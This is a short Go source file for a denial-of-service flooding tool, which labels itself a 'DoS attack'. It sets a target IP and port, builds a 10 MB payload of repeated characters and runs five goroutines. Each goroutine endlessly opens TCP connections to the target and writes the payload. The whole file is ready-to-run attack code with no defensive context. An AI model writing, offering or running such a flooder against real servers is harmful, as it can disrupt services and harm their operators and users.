package main

import (
	"fmt"
	"net"
	"strconv"
	"strings"
	"time"
)

func main() {
	// ======= CONFIGURATION =======
	targetIP := "192.168.1.10"   // Target server IP
	targetPort := "80"           // Target server port
	payloadSizeMB := 10           // Payload size in MB
	concurrentThreads := 5        // Number of concurrent goroutines
	// ==============================

	address := targetIP + ":" + targetPort
	payload := strings.Repeat("A", payloadSizeMB*1024*1024) // 10 MB payload

	fmt.Printf("Starting DoS attack to %s with %d MB payload using %d threads...\n", address, payloadSizeMB, concurrentThreads)

	for i := 0; i < concurrentThreads; i++ {
		go func(id int) {
			for {
				conn, err := net.DialTimeout("tcp", address, 5*time.Second)
				if err != nil {
					fmt.Printf("[Thread %d] Connection failed: %s\n", id, err)
					time.Sleep(1 * time.Second)
					continue
				}

				_, err = conn.Write([]byte(payload))
				if err != nil {
					fmt.Printf("[Thread %d] Write failed: %s\n", id, err)
				}

				conn.Close()
			}
		}(i)
	}

	// Keep the main goroutine alive
	select {}
}
